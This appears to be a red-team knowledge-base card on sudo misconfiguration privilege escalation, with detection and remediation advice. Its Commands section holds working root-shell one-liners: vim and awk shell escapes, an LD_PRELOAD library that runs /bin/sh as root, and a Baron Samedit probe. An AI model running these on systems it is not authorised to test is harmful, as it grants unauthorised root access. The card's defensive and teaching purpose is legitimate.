---
id: PE-SUDO-MISCONFIG
title: "Sudo Misconfiguration & Rule Abuse"
category: privilege-escalation
attack: ["T1548.003"]
platforms: ["linux", "macos"]
tags: ["sudo", "gtfobins", "ld_preload", "sudoers"]
tools: ["sudo", "gtfobins", "gcc"]
risk: high
---
# Sudo Misconfiguration & Rule Abuse

> **ATT&CK:** T1548.003 · **Category:** Privilege Escalation · **Platforms:** linux, macos · **OPSEC risk:** high

## Overview

sudoers rules frequently grant more than intended: NOPASSWD entries, allowed binaries that can spawn shells or read/write arbitrary files (GTFOBins), wildcard rules, or preserved environment variables such as LD_PRELOAD. Enumerating the current user's sudo rights is a standard first step and often yields a direct path to root. Known patched CVEs (e.g. Baron Samedit) are also checked opportunistically.

## Commands

```bash
# List commands the user may run via sudo; look for NOPASSWD, wildcards, GTFOBins binaries, env_keep.
sudo -l
# If vim is sudo-allowed, shell out to a root shell (GTFOBins).
sudo /usr/bin/vim -c ':!/bin/sh'
# awk allowed via sudo spawns a root shell.
sudo awk 'BEGIN{system("/bin/sh")}'
# If sudoers env_keep retains LD_PRELOAD, preload a library whose _init() runs as root.
gcc -fPIC -shared -nostartfiles -o /tmp/x.so <(echo 'void _init(){setuid(0);setgid(0);system("/bin/sh -p");}'); sudo LD_PRELOAD=/tmp/x.so <ALLOWED_BIN>
# Crash test for CVE-2021-3156 (Baron Samedit) on unpatched sudo < 1.9.5p2; a segfault indicates vulnerability.
sudoedit -s '\' $(perl -e 'print "A" x 65536')
```

## Detection & OPSEC

Very high detectability: every sudo invocation is logged by default to the authpriv facility (/var/log/auth.log or /var/log/secure), recording the user, tty, cwd and the exact command run, plus PAM session open/close and any auth failures. A SOC sees the escalation directly, including GTFOBins-style one-liners (sudo vim -c ':!...') which stand out. LD_PRELOAD abuse still logs the sudo call itself. CVE probes produce sudoedit errors/segfaults in logs. This technique is reliable but loud.

## Remediation

Apply least privilege in sudoers: avoid NOPASSWD, never grant editors/interpreters/pagers or binaries with shell escapes, and avoid wildcards and command arguments you don't fully control. Remove LD_PRELOAD/LD_LIBRARY_PATH from env_keep and set Defaults env_reset. Keep sudo patched. Validate with visudo and audit rules centrally; ship auth logs to a SIEM and alert on GTFOBins binary names and unusual sudo targets.

## References

- https://attack.mitre.org/techniques/T1548/003/
- https://gtfobins.github.io/#+sudo
- https://www.sudo.ws/security/advisories/unescape_overflow/

